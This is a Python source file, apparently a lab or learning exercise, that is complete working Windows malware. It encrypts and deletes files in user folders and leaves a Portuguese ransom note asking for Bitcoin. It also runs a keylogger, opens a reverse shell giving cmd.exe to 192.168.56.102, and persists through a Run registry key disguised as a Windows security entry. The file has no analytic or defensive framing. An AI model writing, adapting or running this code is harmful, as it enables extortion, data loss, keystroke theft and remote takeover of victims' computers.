import os, sys, time, socket, shutil, winreg, threading, subprocess
from cryptography.fernet import Fernet

IP, PORTA = "192.168.56.102", 101
TEMP  = os.environ["TEMP"]
CHAVE = os.path.join(TEMP, "chave.key")
LOG   = os.path.join(TEMP, "log.txt")
EXT   = ".vnc"
PULAR = {"windows", "program files", "program files (x86)", "programdata", "appdata",
         "$recycle.bin", "system volume information", "__pycache__"}


def pastas():
    u = os.environ["USERPROFILE"]
    return [os.path.join(u, n) for n in ("Desktop", "Documents", "Downloads",
            "Pictures", "Videos", "Music") if os.path.isdir(os.path.join(u, n))]


def criptografar(chave):
    f, total = Fernet(chave), 0
    for p in pastas():
        for raiz, subs, arqs in os.walk(p):
            subs[:] = [s for s in subs if s.lower() not in PULAR]
            for n in arqs:
                c = os.path.join(raiz, n)
                if n.endswith(EXT):
                    continue
                try:
                    open(c + EXT, "wb").write(f.encrypt(open(c, "rb").read()))
                    os.remove(c)
                    total += 1
                except:
                    pass
    return total


def nota():
    for p in ["C:\\"] + pastas():
        try:
            open(os.path.join(p, "LEIA.txt"), "w").write(
                "Seus arquivos foram criptografados.\nEnvie 1 BTC para ##### em 23 horas.")
        except:
            pass


def keylogger():
    from pynput import keyboard

    def gravar(k):
        try:
            t = k.char
        except AttributeError:
            t = " [%s] " % k
        if t:
            open(LOG, "a", encoding="utf-8").write(t)

    with keyboard.Listener(on_press=gravar) as l:
        l.join()


def shell():
    while True:
        try:
            s = socket.socket()
            s.connect((IP, PORTA))
            subprocess.call(["cmd.exe"], stdin=s.fileno(), stdout=s.fileno(), stderr=s.fileno())
            s.close()
        except:
            pass
        time.sleep(10)


def persistir():
    if getattr(sys, "frozen", False):
        origem, alvo = sys.executable, os.path.join(TEMP, "svchost_host.exe")
        comando = f'"{alvo}"'
    else:
        origem, alvo = __file__, os.path.join(TEMP, "svchost_host.py")
        pyw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
        comando = f'"{pyw}" "{alvo}"'

    try:
        shutil.copy2(origem, alvo)
    except:
        pass
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                           r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, "WindowsSecurityHealth", 0, winreg.REG_SZ, comando)
    except:
        pass


def main():
    novo = not os.path.exists(CHAVE)
    if novo:
        chave = Fernet.generate_key()
        open(CHAVE, "wb").write(chave)
        open(LOG, "w", encoding="utf-8").write("CHAVE: " + chave.decode() + "\n\n")
    else:
        chave = open(CHAVE, "rb").read()

    persistir()
    threading.Thread(target=shell, daemon=True).start()

    if novo:
        print(criptografar(chave), "arquivos criptografados")
        nota()

    keylogger()


if __name__ == "__main__":
    main()
